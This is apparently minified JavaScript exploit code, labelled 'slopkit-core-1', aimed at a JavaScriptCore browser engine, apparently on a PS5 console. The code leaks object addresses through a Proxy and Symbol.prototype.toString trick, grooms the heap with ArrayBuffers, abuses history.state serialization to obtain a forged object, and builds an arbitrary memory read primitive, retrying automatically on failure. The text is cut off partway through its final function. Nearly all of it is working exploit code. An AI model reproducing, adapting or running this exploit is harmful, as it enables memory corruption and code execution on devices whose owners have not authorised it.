let DRAIN_COUNT=512;const AUTO_RETRY_DELAY_MS=50;const K=2;const DUPLICATE_INDEX=2;const CONTROL_INDEX=65535;const CONTROL_INT=-64e3;const FILLER_BIGINTS=K-1;const FILLER_OBJECTS=65534-K
;const EXPECTED_LENGTH=327681;const CELL_BYTES=48;const FUNCTION_BYTES=32;const NATIVE_EXECUTABLE_BYTES=56;const HOLDER_BYTES=64;const CARRIER_SLOTS=function(){try{
const q=new URLSearchParams(location.search).get("slots");const n=q?parseInt(q,10):0;if(n>=1e5&&n<=4e7)return n}catch(e){}return 12e6}();const CARRIER_BYTES=CARRIER_SLOTS*8;const CAPTURE_DELAY_MS=50
;const COMPOSE_DELAY_MS=100;const symbolToString=Symbol.prototype.toString;const _gOverride=function(){const out={};try{const q=new URLSearchParams(location.search).getAll("g");for(const item of q){
const[k,v]=item.split(":");const n=v&&v.startsWith("0x")?parseInt(v,16):parseInt(v,10);if(k&&n>0)out[k]=n}}catch(e){}return out}()
;const _g=(name,dflt)=>typeof _gOverride[name]==="number"?_gOverride[name]:dflt;if(typeof _gOverride.drain==="number")DRAIN_COUNT=_gOverride.drain;const DRAIN_SIZE=_g("drainsz",65536)
;const SLAB_SIZE=_g("slab",4194304);const BUTTERFLY_HOLE_SIZE=_g("bfly",528384);const SEPARATOR_SIZE=_g("sep",65536);const EARLY_HOLE_SIZE=_g("early",458752);const GUARD_SIZE=_g("guard",589824)
;const PREDECESSOR_SIZE=_g("pred",524288);const FINAL_HOLE_SIZE=_g("final",524288);const RW_BUFFER_SIZE=256;const IDENT_OFFSET=32;const LEAK_SLOT_INDEX=2;const LEAK_SLOT_OFFSET=16+8*LEAK_SLOT_INDEX
;const REVISION="slopkit-core-1";const attemptKey=`${REVISION}:attempts`;const burstKey=`${REVISION}:burst`;const rwHeader=new Uint8Array(CELL_BYTES)
;const targetHeader=new Uint8Array(NATIVE_EXECUTABLE_BYTES);const holderHeader=new Uint8Array(HOLDER_BYTES);const scratchBits=new ArrayBuffer(8);const scratchBytes=new Uint8Array(scratchBits)
;const scratchWords=new Uint32Array(scratchBits);const scratchDouble=new Float64Array(scratchBits);const identityMagic=new Uint8Array([90,165,195,60,222,173,190,239])
;const identityBytes=new Uint8Array(8);let attemptNumber=0;let attemptCeiling=0;let keepIndex=0;let stopped=false;let keepAlive=null;let onEvent=null;let criticalBarrier=null;let settleResolve=null
;let settleReject=null;let running=false;let referenceTarget=null;let rwBuffer=null;let rwView=null;let rwMirror=null;let targetBuffer=null;let targetView=null;const nativeTarget=parseInt
;let fakeHost=null;let lengthWord=null;let anchorElement=null;let markerObjectA=null;let markerObjectB=null;let targetHolder=null;let holderGuardA=null;let holderGuardB=null;let fillerGraph=null
;let outerGraph=null;let leakedScope=null;let getterCarrier=null;let preparedSymbolObject=null;let capturedString=null;let capturedWords=null;let copiedLength=0;let captureState=0
;let captureError=null;let hostAddress=NaN;let fakeAddress=NaN;let predecessorWords=null;let pointerLow=0;let pointerHigh=0;let targetAddress=NaN;let targetAddressLow=0;let targetAddressHigh=0
;let nativeTargetAddress=NaN;let anchorElementAddress=NaN;let markerAAddress=NaN;let markerBAddress=NaN;let rwOriginalVector=NaN;let rwHeaderOK=false;let holderHeaderOK=false
;let functionHeaderOK=false;let nativeExecutableHeaderOK=false;let functionStructureID=0;let nativeExecutableStructureID=0;let executableAddress=NaN;let nativeFunctionAddress=NaN
;let nativeConstructorAddress=NaN;let pointersRepeated=false;let restoreObserved=false;let retrySafe=false;let retryScheduled=false;let attemptPersisted=false;let candidateEverReturned=false
;let candidateMutationStarted=false;let zeroHeaderMiss=false;let identityResult=0;let compositionState=0;let compositionLength=0;let compositionError=null;let liveCandidate=null;let fakeReleased=false
;const UNSEEN=-1;const profile={carrierSID:UNSEEN,carrierType:UNSEEN,carrierFlags:UNSEEN,carrierMode:UNSEEN,carrierByte28:UNSEEN,holderSID:UNSEEN,holderType:UNSEEN,holderFlags:UNSEEN,
functionSID:UNSEEN,functionType:UNSEEN,functionFlags:UNSEEN,nativeExecSID:UNSEEN,nativeExecType:UNSEEN,nativeExecFlags:UNSEEN,cellSize:UNSEEN,vectorOffset:16,inlineSlotOffset:16,butterflyOffset:8,
vectorOffsetMeasured:false};function resetProfile(){profile.carrierSID=UNSEEN;profile.carrierType=UNSEEN;profile.carrierFlags=UNSEEN;profile.carrierMode=UNSEEN;profile.carrierByte28=UNSEEN
;profile.holderSID=UNSEEN;profile.holderType=UNSEEN;profile.holderFlags=UNSEEN;profile.functionSID=UNSEEN;profile.functionType=UNSEEN;profile.functionFlags=UNSEEN;profile.nativeExecSID=UNSEEN
;profile.nativeExecType=UNSEEN;profile.nativeExecFlags=UNSEEN}function hex(value){return`0x${value.toString(16)}`}function buffer(size){return new ArrayBuffer(size)}function allZero(bytes,start,end){
for(let i=start;i<end;++i){if(bytes[i]!==0)return false}return true}function uint32At(bytes,offset){return bytes[offset]+bytes[offset+1]*256+bytes[offset+2]*65536+bytes[offset+3]*16777216}
function low48At(bytes,offset){return bytes[offset]+bytes[offset+1]*256+bytes[offset+2]*65536+bytes[offset+3]*16777216+bytes[offset+4]*4294967296+bytes[offset+5]*1099511627776}
function readBytes(destination,source,count){for(let i=0;i<count;++i)destination[i]=source[i]}function sameBytes(left,right,count){for(let i=0;i<count;++i){if(left[i]!==right[i])return false}
return true}function readTwiceMatches(destination,source,count){readBytes(destination,source,count);return sameBytes(destination,source,count)}function aimCarrier(candidate,address){
const high=Math.floor(address/4294967296);scratchWords[0]=address-high*4294967296;scratchWords[1]=high;for(let i=0;i<8;++i)candidate[16+i]=scratchBytes[i]}function restoreCarrier(candidate){
for(let i=0;i<8;++i)candidate[16+i]=rwHeader[16+i]}function pointerFromWords(words,offset){if(words[offset+3]!==0)return NaN;return words[offset]+words[offset+1]*65536+words[offset+2]*4294967296}
function plausibleCell(value){return value>4294967296&&value<=0xffffffffffff&&value<=9007199254740991&&Math.floor(value)===value&&value%8===0}function plausibleAddress(value){
return value>4294967296&&value<=0xffffffffffff&&value<=9007199254740991&&Math.floor(value)===value}function canonicalLow48(bytes,offset){return bytes[offset+6]===0&&bytes[offset+7]===0}
function dumpHex(bytes,count){let out="";for(let i=0;i<count;++i)out+=bytes[i].toString(16).padStart(2,"0");return out}function encodedHeaderNumber(){const raw=new ArrayBuffer(8)
;const u32=new Uint32Array(raw);const f64=new Float64Array(raw);u32[0]=16976;u32[1]=17180672;return f64[0]}function emit(tag,detail){if(onEvent===null)return;try{
onEvent(tag,detail===undefined?"":String(detail),attemptNumber)}catch{}}function checkCarrierIdentity(candidate){
if(!plausibleAddress(rwOriginalVector)||rwOriginalVector%8!==0||IDENT_OFFSET+8>RW_BUFFER_SIZE)return 0;aimCarrier(candidate,rwOriginalVector+IDENT_OFFSET);readBytes(identityBytes,rwView,8)
;restoreCarrier(candidate);return sameBytes(identityBytes,identityMagic,8)&&rwView[0]===60?1:-1}function runIdentityProof(candidate){candidateMutationStarted=true
;identityResult=checkCarrierIdentity(candidate);return identityResult===1}function ceilingReached(){return attemptCeiling>0&&attemptNumber>=attemptCeiling}function giveUp(reason){stopped=true
;emit("CORE-GIVE-UP",`reason=${reason}-attempts=${attemptNumber}`);const reject=settleReject;settleResolve=null;settleReject=null;running=false
;if(reject!==null)reject(new Error(`core: gave up after ${attemptNumber} attempts (${reason})`))}function failed(){if(ceilingReached()){giveUp("attempt-ceiling");return}
emit("AUTO-RETRY-AFTER-FAILURE",`attempt=${attemptNumber}`);stopped=false;retryScheduled=false;setTimeout(()=>{try{history.replaceState(null,"")}catch{}attemptNumber++;startAttempt()
},AUTO_RETRY_DELAY_MS)}function releaseAttemptAllocations(){referenceTarget=null;rwBuffer=null;rwView=null;rwMirror=null;targetBuffer=null;targetView=null;fakeHost=null;lengthWord=null
;anchorElement=null;markerObjectA=null;markerObjectB=null;targetHolder=null;holderGuardA=null;holderGuardB=null;fillerGraph=null;outerGraph=null;leakedScope=null;getterCarrier=null
;preparedSymbolObject=null;capturedString=null;capturedWords=null;predecessorWords=null;keepAlive=null;try{history.replaceState(null,"")}catch{}if(typeof globalThis.gc==="function"){try{
globalThis.gc()}catch{}}}function scheduleSafeRetry(reason){if(retryScheduled||stopped)return;const candidateStateSafe=!candidateEverReturned||zeroHeaderMiss&&!candidateMutationStarted
;if(!retrySafe||!candidateStateSafe||candidateMutationStarted||!attemptPersisted){
emit("AUTO-RETRY-NOT-SCHEDULED",`reason=${reason}`+`-safe=${retrySafe}`+`-candidate-seen=${candidateEverReturned}`+`-candidate-mutated=${candidateMutationStarted}`+`-candidate-state-safe=${candidateStateSafe}`+`-attempt-persisted=${attemptPersisted}`)
;failed();return}if(ceilingReached()){giveUp("attempt-ceiling");return}retryScheduled=true;const nextAttempt=attemptNumber+1;emit("AUTO-RETRY-SCHEDULED",`reason=${reason}-next-attempt=${nextAttempt}`)
;releaseAttemptAllocations();setTimeout(()=>{const candidateStillSafe=!candidateEverReturned||zeroHeaderMiss&&!candidateMutationStarted
;if(!retrySafe||!candidateStillSafe||candidateMutationStarted||stopped){
emit("AUTO-RETRY-CANCELLED",`reason=${reason}`+`-retry-safe=${retrySafe}`+`-candidate-safe=${candidateStillSafe}`+`-candidate-mutated=${candidateMutationStarted}`);failed();return}
attemptNumber=nextAttempt;startAttempt()},Math.max(AUTO_RETRY_DELAY_MS,750))}function finishEarlySafeAttempt(tag,extra,reason){retrySafe=true
;emit(tag,`${extra}-retry-safe=true-candidate-seen=false`+"-candidate-mutated=false");scheduleSafeRetry(reason)}function resetAttemptState(){referenceTarget=null;rwBuffer=null;rwView=null
;rwMirror=null;targetBuffer=null;targetView=null;fakeHost=null;lengthWord=null;anchorElement=null;markerObjectA=null;markerObjectB=null;targetHolder=null;holderGuardA=null;holderGuardB=null
;fillerGraph=null;outerGraph=null;leakedScope=null;getterCarrier=null;preparedSymbolObject=null;capturedString=null;capturedWords=null;copiedLength=0;captureState=0;captureError=null;hostAddress=NaN
;fakeAddress=NaN;predecessorWords=null;keepAlive=new Array(DRAIN_COUNT+3);keepIndex=0;pointerLow=0;pointerHigh=0;targetAddress=NaN;targetAddressLow=0;targetAddressHigh=0;nativeTargetAddress=NaN
;anchorElementAddress=NaN;markerAAddress=NaN;markerBAddress=NaN;rwOriginalVector=NaN;rwHeaderOK=false;holderHeaderOK=false;functionHeaderOK=false;nativeExecutableHeaderOK=false;functionStructureID=0
;nativeExecutableStructureID=0;executableAddress=NaN;nativeFunctionAddress=NaN;nativeConstructorAddress=NaN;pointersRepeated=false;restoreObserved=false;retrySafe=false;retryScheduled=false
;candidateEverReturned=false;candidateMutationStarted=false;zeroHeaderMiss=false;identityResult=0;identityBytes.fill(0);compositionState=0;compositionLength=0;compositionError=null;liveCandidate=null
;resetProfile();rwHeader.fill(0);targetHeader.fill(0);holderHeader.fill(0)}function startAttempt(){if(fakeReleased)return;if(stopped)return;resetAttemptState();try{
sessionStorage.setItem(attemptKey,String(attemptNumber));attemptPersisted=sessionStorage.getItem(attemptKey)===String(attemptNumber)}catch{}
emit("ATTEMPT-START",`attempt-persisted=${attemptPersisted}`+`-capture-ms=${CAPTURE_DELAY_MS}-compose-ms=${COMPOSE_DELAY_MS}`);try{buildAndStoreGraph()
;for(let i=0;i<8;++i)rwView[IDENT_OFFSET+i]=identityMagic[i];prepareAddrof()}catch(error){finishEarlySafeAttempt("SETUP-THREW",`${error?.name}:${String(error?.message).slice(0,80)}`,"setup-threw")}}
function leakScopeObject(){class Leaker{leak(){return super.foo}}Leaker.prototype.__proto__=new Proxy({},{get:function(target,property,receiver){return receiver}});const leak=Leaker.prototype.leak
;return function(){return leak()}()}function prepareSymbolWrapper(F){leakedScope=leakScopeObject();if(leakedScope===undefined||leakedScope===null)throw new Error("scope-not-leaked")
;for(let i=0;i<512;i++)leakedScope[`p${i}`]=i;for(let j=0;j<8;j++)leakedScope[j]=1.1*j;Object.defineProperty(leakedScope,"g",{get:F,configurable:true});return Object(leakedScope.g)}
function buildFakeHost(){rwBuffer=new ArrayBuffer(RW_BUFFER_SIZE);rwView=new Uint8Array(rwBuffer);rwMirror=new Uint8Array(rwBuffer);rwMirror[0]=60;targetBuffer=new ArrayBuffer(32)
;targetView=new Uint8Array(targetBuffer);targetView[0]=165;lengthWord={keep:1364283729};fakeHost={q0:encodedHeaderNumber(),q1:1.1,q2:rwView,q3:lengthWord,q4:2.2,q5:3.3};delete fakeHost.q1
;delete fakeHost.q4;delete fakeHost.q5
;if(!Number.isFinite(fakeHost.q0)||fakeHost.q2!==rwView||fakeHost.q3!==lengthWord||rwView[0]!==60||targetView[0]!==165||typeof nativeTarget!=="function")throw new Error("fake-host-shape-failed")
;anchorElement=document.createElement("textarea");markerObjectA={marker:1296126539,kind:"probe-marker-a"};markerObjectB={marker:1296126540,kind:"probe-marker-b"};holderGuardA={marker:1213156420}
;holderGuardB={marker:1196769618};targetHolder={q0:nativeTarget,q1:anchorElement,q2:markerObjectA,q3:markerObjectB,q4:holderGuardA,q5:holderGuardB}
;if(targetHolder.q0!==nativeTarget||targetHolder.q1!==anchorElement||targetHolder.q2!==markerObjectA||targetHolder.q3!==markerObjectB||targetHolder.q4!==holderGuardA||targetHolder.q5!==holderGuardB||anchorElement===null||typeof anchorElement!=="object"||markerObjectA.marker!==1296126539||markerObjectB.marker!==1296126540)throw new Error("probe-holder-shape-failed")
}function buildAndStoreGraph(){referenceTarget={marker:1364283729,kind:"serialized-reference"};buildFakeHost();emit("SSV-BUILD",`k=${K}-n=${DRAIN_COUNT}`);fillerGraph=new Array(65533);let pos=0
;const huge=1n<<40n;for(let b=0;b<FILLER_BIGINTS;++b)fillerGraph[pos++]=huge+BigInt(b);for(let o=0;o<FILLER_OBJECTS;++o)fillerGraph[pos++]={};outerGraph=new Array(CONTROL_INDEX+1)
;outerGraph[0]=fillerGraph;outerGraph[1]=referenceTarget;outerGraph[2]=referenceTarget;outerGraph[CONTROL_INDEX]=CONTROL_INT;emit("SSV-BUILT",`duplicate-index=${DUPLICATE_INDEX}`)
;emit("SSV-STORE-ENTER",`writer-ref=0x${(65536-K).toString(16)}`);history.replaceState(outerGraph,"");emit("SSV-STORED","fake-host-and-probe-holder-not-serialized")}function prepareAddrof(){
capturedWords=new Uint16Array(16);getterCarrier=function getterCarrierFunction(){return 7};emit("ADDROF-PREP-BEGIN",`slots=${CARRIER_SLOTS}-bytes=${CARRIER_BYTES}`);getterCarrier[0]=fakeHost
;for(let i=1;i<CARRIER_SLOTS;i++)getterCarrier[i]=0;getterCarrier[1]=targetHolder;getterCarrier[2]=fakeHost;getterCarrier[3]=targetHolder;emit("ADDROF-CARRIER-DONE","host-holder-host-holder")
;preparedSymbolObject=prepareSymbolWrapper(getterCarrier);emit("ADDROF-WRAPPER-READY",`wait=${CAPTURE_DELAY_MS}ms`);setTimeout(runAddrofCapture,CAPTURE_DELAY_MS)
;setTimeout(beginComposition,COMPOSE_DELAY_MS)}function runAddrofCapture(){try{capturedString=symbolToString.call(preparedSymbolObject);copiedLength=capturedString.length
;for(let i=0;i<16;i++)capturedWords[i]=capturedString.charCodeAt(7+i);captureState=1}catch(error){captureError=error;captureState=-1}}function fillRawCellPointers(backing,pointer){
pointerHigh=Math.floor(pointer/4294967296);pointerLow=pointer-pointerHigh*4294967296
;if(!plausibleCell(pointer)||pointerHigh<0||pointerHigh>65535||Math.floor(pointerLow)!==pointerLow||pointerLow<0||pointerLow>4294967295||pointerLow+pointerHigh*4294967296!==pointer)throw new Error("invalid-low48-fake-address")
;predecessorWords=new Uint32Array(backing);for(let i=0;i<predecessorWords.length;i+=2){predecessorWords[i]=pointerLow;predecessorWords[i+1]=pointerHigh}const last=predecessorWords.length-2
;if(predecessorWords[0]!==pointerLow||predecessorWords[1]!==pointerHigh||predecessorWords[last]!==pointerLow||predecessorWords[last+1]!==pointerHigh)throw new Error("pointer-fill-verification-failed")
}function clearPredecessor(){if(predecessorWords!==null)predecessorWords.fill(0)}function loadHistoryCritical(){let result=null;let candidate=null;let rwHeaderCaptured=false;let rwVectorTouched=false
;try{result=history.state;compositionLength=result.length;if(compositionLength!==EXPECTED_LENGTH){result[DUPLICATE_INDEX]=undefined;result=null;clearPredecessor();retrySafe=true;compositionState=3
;return}if(result[1]===result[DUPLICATE_INDEX]){result[DUPLICATE_INDEX]=undefined;candidate=null;result=null;clearPredecessor();retrySafe=true;compositionState=2;return}
candidate=result[DUPLICATE_INDEX];candidateEverReturned=true;result[DUPLICATE_INDEX]=undefined;result=null;readBytes(rwHeader,candidate,CELL_BYTES);rwHeaderCaptured=true
;const rwSID=uint32At(rwHeader,0);const rwButterfly=low48At(rwHeader,8);const rwLength=uint32At(rwHeader,24);rwOriginalVector=low48At(rwHeader,16);const rwTailByte=rwHeader[32]
;const rwOffsetZero=allZero(rwHeader,33,40)&&(rwTailByte===0||rwTailByte===2);profile.carrierSID=rwSID;profile.carrierType=rwHeader[5];profile.carrierFlags=rwHeader[6];profile.carrierMode=rwHeader[28]
;profile.carrierByte28=rwHeader[40];profile.carrierByte20=rwHeader[32]
;rwHeaderOK=rwSID>=256&&rwSID<134217728&&rwHeader[4]===0&&(rwHeader[7]===0||rwHeader[7]===1)&&rwHeader[14]===0&&rwHeader[15]===0&&rwButterfly>4294967296&&rwButterfly%8===0&&rwHeader[22]===0&&rwHeader[23]===0&&rwOriginalVector>4294967296&&rwOriginalVector%8===0&&rwLength===RW_BUFFER_SIZE&&rwHeader[29]===0&&rwHeader[30]===0&&rwHeader[31]===0&&rwOffsetZero
;if(!rwHeaderOK){zeroHeaderMiss=allZero(rwHeader,0,CELL_BYTES);retrySafe=zeroHeaderMiss&&!rwVectorTouched&&!candidateMutationStarted;candidate=null;clearPredecessor();compositionState=3;return}
rwVectorTouched=true;const identityProved=runIdentityProof(candidate);rwVectorTouched=false;if(!identityProved){candidate=null;clearPredecessor();compositionState=3;return}
for(let i=0;i<8;++i)scratchBytes[i]=rwHeader[i];if(scratchBytes[6]>=2){scratchBytes[6]-=2}else{scratchBytes[6]=scratchBytes[6]+256-2&255;scratchBytes[7]=scratchBytes[7]-1&255}
const upgradedHeader=scratchDouble[0];const upgradedFinite=upgradedHeader===upgradedHeader&&upgradedHeader!==Infinity&&upgradedHeader!==-Infinity;if(!upgradedFinite){candidate=null;clearPredecessor()
;compositionState=3;return}candidateMutationStarted=true;fakeHost.q0=upgradedHeader;if(fakeHost.q0!==upgradedHeader){candidate=null;clearPredecessor();compositionState=3;return}rwVectorTouched=true
;aimCarrier(candidate,targetAddress);const holderRepeated=readTwiceMatches(holderHeader,rwView,HOLDER_BYTES);const holderSID=uint32At(holderHeader,0)
;const holderButterflyZero=allZero(holderHeader,8,16);nativeTargetAddress=low48At(holderHeader,16);anchorElementAddress=low48At(holderHeader,24);markerAAddress=low48At(holderHeader,32)
;markerBAddress=low48At(holderHeader,40);const holderGuardAAddress=low48At(holderHeader,48);const holderGuardBAddress=low48At(holderHeader,56);profile.holderSID=holderSID
;profile.holderType=holderHeader[5];profile.holderFlags=holderHeader[6]
;holderHeaderOK=holderRepeated&&holderSID>=256&&holderSID<134217728&&targetAddress%16===0&&holderHeader[4]===0&&(holderHeader[7]===0||holderHeader[7]===1)&&holderButterflyZero&&plausibleCell(nativeTargetAddress)&&plausibleCell(anchorElementAddress)&&plausibleCell(markerAAddress)&&plausibleCell(markerBAddress)&&plausibleCell(holderGuardAAddress)&&plausibleCell(holderGuardBAddress)&&canonicalLow48(holderHeader,16)&&canonicalLow48(holderHeader,24)&&canonicalLow48(holderHeader,32)&&canonicalLow48(holderHeader,40)&&canonicalLow48(holderHeader,48)&&canonicalLow48(holderHeader,56)&&nativeTargetAddress!==anchorElementAddress&&nativeTargetAddress!==markerAAddress&&anchorElementAddress!==markerAAddress&&markerAAddress!==markerBAddress&&holderGuardAAddress!==holderGuardBAddress
;if(!holderHeaderOK){restoreCarrier(candidate);rwVectorTouched=false;candidate=null;clearPredecessor();compositionState=3;return}aimCarrier(candidate,nativeTargetAddress)
;readBytes(targetHeader,rwView,FUNCTION_BYTES);functionStructureID=uint32At(targetHeader,0);const functionButterfly=low48At(targetHeader,8);const functionScope=low48At(targetHeader,16)
;executableAddress=low48At(targetHeader,24);profile.functionSID=functionStructureID;profile.functionType=targetHeader[5];profile.functionFlags=targetHeader[6];const functionType1=targetHeader[5]
;functionHeaderOK=functionStructureID>=256&&functionStructureID<134217728&&nativeTargetAddress%16===0&&targetHeader[4]===0&&(targetHeader[7]===0||targetHeader[7]===1)&&targetHeader[14]===0&&targetHeader[15]===0&&targetHeader[22]===0&&targetHeader[23]===0&&targetHeader[30]===0&&targetHeader[31]===0&&functionButterfly>4294967296&&functionButterfly<=0xffffffffffff&&functionButterfly%8===0&&functionScope>4294967296&&functionScope<=0xffffffffffff&&functionScope%8===0&&executableAddress>4294967296&&executableAddress<=0xffffffffffff&&executableAddress%16===0&&(executableAddress&1)===0
;if(!functionHeaderOK){restoreCarrier(candidate);rwVectorTouched=false;candidate=null;clearPredecessor();compositionState=3;return}aimCarrier(candidate,executableAddress)
;readBytes(targetHeader,rwView,NATIVE_EXECUTABLE_BYTES);nativeExecutableStructureID=uint32At(targetHeader,0);nativeFunctionAddress=low48At(targetHeader,40)
;nativeConstructorAddress=low48At(targetHeader,48);profile.nativeExecSID=nativeExecutableStructureID;profile.nativeExecType=targetHeader[5];profile.nativeExecFlags=targetHeader[6];try{
globalThis.__ps5NativeCtor=nativeConstructorAddress}catch(e){}const nativeExecType1=targetHeader[5]
;nativeExecutableHeaderOK=nativeExecutableStructureID>=256&&nativeExecutableStructureID<134217728&&targetHeader[4]===0&&(targetHeader[7]===0||targetHeader[7]===1)&&targetHeader[46]===0&&targetHeader[47]===0&&targetHeader[54]===0&&targetHeader[55]===0&&plausibleAddress(nativeFunctionAddress)&&plausibleAddress(nativeConstructorAddress)&&canonicalLow48(targetHeader,40)&&canonicalLow48(targetHeader,48)&&nativeFunctionAddress!==nativeConstructorAddress
;if(!nativeExecutableHeaderOK){restoreCarrier(candidate);rwVectorTouched=false;candidate=null;clearPredecessor();compositionState=3;return}aimCarrier(candidate,nativeTargetAddress)
;const executableAddress2=low48At(rwView,24);const functionType2=rwView[5];aimCarrier(candidate,executableAddress);const nativeFunctionAddress2=low48At(rwView,40)
;const nativeConstructorAddress2=low48At(rwView,48);const nativeExecutableType2=rwView[5]
;pointersRepeated=executableAddress2===executableAddress&&nativeFunctionAddress2===nativeFunctionAddress&&nativeConstructorAddress2===nativeConstructorAddress&&functionType2===functionType1&&nativeExecutableType2===nativeExecType1
;restoreCarrier(candidate);rwVectorTouched=false;targetView[0]=165;rwMirror[0]=60;restoreObserved=rwView[0]===60&&rwMirror[0]===60&&targetView[0]===165;liveCandidate=candidate;candidate=null
;clearPredecessor();compositionState=1}catch(error){retrySafe=candidate===null&&result===null&&!rwHeaderCaptured&&error?.name==="TypeError";if(result!==null){try{result[DUPLICATE_INDEX]=undefined
}catch{}}if(candidate!==null&&rwHeaderCaptured&&rwVectorTouched){try{restoreCarrier(candidate)}catch{}}candidate=null;result=null;try{targetView[0]=165}catch{}try{rwMirror[0]=60}catch{}try{
clearPredecessor()}catch{}compositionError=error;compositionState=-1}}function runGroomAndLoad(){try{emit("SSV-GROOM-ENTER",`n=${DRAIN_COUNT}`);const channel=new MessageChannel;channel.port1.close()
;channel.port2.close();for(let i=0;i<DRAIN_COUNT;++i)keepAlive[keepIndex++]=buffer(DRAIN_SIZE);let slab=buffer(SLAB_SIZE);channel.port1.postMessage(0,[slab]);slab=null
;const butterflyHole1=buffer(BUTTERFLY_HOLE_SIZE);const butterflyHole2=buffer(BUTTERFLY_HOLE_SIZE);const separator=buffer(SEPARATOR_SIZE);const earlyHole=buffer(EARLY_HOLE_SIZE)
;const guard=buffer(GUARD_SIZE);const predecessor=buffer(PREDECESSOR_SIZE);const finalHole=buffer(FINAL_HOLE_SIZE);fillRawCellPointers(predecessor,fakeAddress);keepAlive[keepIndex++]=separator
;keepAlive[keepIndex++]=guard;keepAlive[keepIndex++]=predecessor;emit("PREDECESSOR-FILLED",`qwords=${PREDECESSOR_SIZE/8}`+`-fake=${hex(fakeAddress)}`);criticalBarrier(fakeAddress,targetAddress)
;channel.port1.postMessage(0,[butterflyHole1,butterflyHole2,earlyHole,finalHole]);loadHistoryCritical()}catch(error){try{clearPredecessor()}catch{}retrySafe=true;compositionError=error
;compositionState=-1}reportComposition()}let barrierNode=null;function ensureBarrierNode(){if(barrierNode!==null)return;try{barrierNode=document.createElement("div")
;barrierNode.style.cssText="position:absolute;left:-9999px;top:0";document.body.appendChild(barrierNode)}catch{barrierNode=null}}function defaultCriticalBarrier(fake,target){try{
const line=`CRITICAL-LOAD-NEXT-fake=${hex(fake)}-target=${hex(target)}`;if(barrierNode!==null){barrierNode.textContent=line;void barrierNode.offsetWidth}void new Blob([line],{type:"text/plain"});try{
sessionStorage.setItem(burstKey,line)}catch{}}catch{}}function beginComposition(){if(captureState===0){finishEarlySafeAttempt("ADDROF-NO-RESULT","capture-task-did-not-finish","addrof-no-result")
;return}if(captureState<0){finishEarlySafeAttempt("ADDROF-THREW",`${captureError?.name}:`+String(captureError?.message).slice(0,80),"addrof-threw");return}const a0=pointerFromWords(capturedWords,0)
;const b0=pointerFromWords(capturedWords,4);const a1=pointerFromWords(capturedWords,8);const b1=pointerFromWords(capturedWords,12);const repeated=a0===a1&&b0===b1;const distinct=a0!==b0
;const plausible=plausibleCell(a0)&&plausibleCell(b0)&&plausibleCell(a1)&&plausibleCell(b1);const fakeChars=copiedLength>=8?copiedLength-8:0;const sourceCovered=fakeChars*2<=CARRIER_BYTES
;emit("ADDROF-RETURNED",REVISION);emit("ADDROF-COPY",`chars=${copiedLength}-source-covered=${sourceCovered}`)
;emit("ADDROF-POINTERS",`HOST=${hex(a0)}-TARGET=${hex(b0)}`+`-HOST2=${hex(a1)}-TARGET2=${hex(b1)}`);if(!(repeated&&distinct&&plausible&&sourceCovered)){
finishEarlySafeAttempt("ADDROF-FAIL",`repeat=${repeated}-distinct=${distinct}`+`-plausible=${plausible}-covered=${sourceCovered}`,"addrof-validation");return}hostAddress=a0;targetAddress=b0
;targetAddressHigh=Math.floor(targetAddress/4294967296);targetAddressLow=targetAddress-targetAddressHigh*4294967296
;if(targetAddressHigh<0||targetAddressHigh>65535||targetAddressLow<0||targetAddressLow>4294967295||Math.floor(targetAddressLow)!==targetAddressLow||targetAddressLow+targetAddressHigh*4294967296!==targetAddress){
finishEarlySafeAttempt("TARGET-ADDRESS-FAIL",`target=${hex(targetAddress)}`,"target-address");return}fakeAddress=hostAddress+16;if(!plausibleCell(fakeAddress)||fakeAddress-hostAddress!==16){
finishEarlySafeAttempt("FAKE-ADDRESS-FAIL",`host=${hex(hostAddress)}`,"fake-address");return}emit("FAKE-ADDRESS",`host=${hex(hostAddress)}-fake=${hex(fakeAddress)}`+"-delta=0x10");runGroomAndLoad()}
function reportComposition(){if(compositionState<0){emit(retrySafe?"SSV-PLACEMENT-MISS":"LOAD-THREW",`${compositionError?.name}:`+String(compositionError?.message).slice(0,80))
;if(!retrySafe)failed();else scheduleSafeRetry("placement-throw");return}if(compositionState===2){emit("NORMAL-CLONE-MISS","known-reference-returned=true");scheduleSafeRetry("normal-clone-miss")
;return}if(compositionState===3){
emit(identityResult===-1?"CARRIER-IDENTITY-FAIL":zeroHeaderMiss?"ZERO-HEADER-MISS":retrySafe?"COMPOSITION-LENGTH-MISS":"VALIDATION-MISMATCH",`rw=${rwHeaderOK}-holder=${holderHeaderOK}`+`-function=${functionHeaderOK}`+`-native-executable=${nativeExecutableHeaderOK}`+`-repeat=${pointersRepeated}-retry-safe=${retrySafe}`+`-identity=${identityResult}`+`-hex=${dumpHex(rwHeader,CELL_BYTES)}`)
;if(!retrySafe)failed();else scheduleSafeRetry(zeroHeaderMiss?"zero-header-miss":"composition-length-mismatch");return}if(compositionState===0){emit("NO-RESULT","critical-load-did-not-finish")
;failed();return}emit("SSV-RETURNED-CLEARED",`length=${compositionLength}`+"-predecessor-cleared=true")
;emit("RW-CARRIER",`sid=${hex(profile.carrierSID)}`+`-vector=${hex(rwOriginalVector)}`+`-length=${hex(uint32At(rwHeader,24))}`+`-mode=${hex(profile.carrierMode)}`)
;emit("HOLDER",`cell=${hex(targetAddress)}`+`-textarea=${hex(anchorElementAddress)}`+`-markerA=${hex(markerAAddress)}-markerB=${hex(markerBAddress)}`)
;emit("JSC-PROFILE",`u8=${hex(profile.carrierType)}`+`-u8flags=${hex(profile.carrierFlags)}`+`-mode=${hex(profile.carrierMode)}`+`-obj=${hex(profile.holderType)}`+`-objflags=${hex(profile.holderFlags)}`+`-fn=${hex(profile.functionType)}`+`-fnflags=${hex(profile.functionFlags)}`+`-nx=${hex(profile.nativeExecType)}`+`-nxflags=${hex(profile.nativeExecFlags)}`)
;emit("RW-HEADER-HEX",dumpHex(rwHeader,CELL_BYTES))
;const leakPass=rwHeaderOK&&holderHeaderOK&&functionHeaderOK&&nativeExecutableHeaderOK&&pointersRepeated&&restoreObserved&&compositionLength===EXPECTED_LENGTH&&liveCandidate!==null;if(!leakPass){
emit("READ-PRIMITIVE-MISMATCH",`rw=${rwHeaderOK}`+`-holder=${holderHeaderOK}-function=${functionHeaderOK}`+`-native=${nativeExecutableHeaderOK}`+`-repeat=${pointersRepeated}-restore=${restoreObserved}`)
;liveCandidate=null;failed();return}emit("READ-PRIMITIVE-PASS","arbitrary-read-established"+"-firmware-offsets-asserted=none");try{history.replaceState(null,"")}catch{}stopped=true;running=false
;const resolve=settleResolve;settleResolve=null;settleReject=null;if(resolve!==null)resolve(buildCarrier())}function buildCarrier(){profile.cellSize=32;return{aim(address){
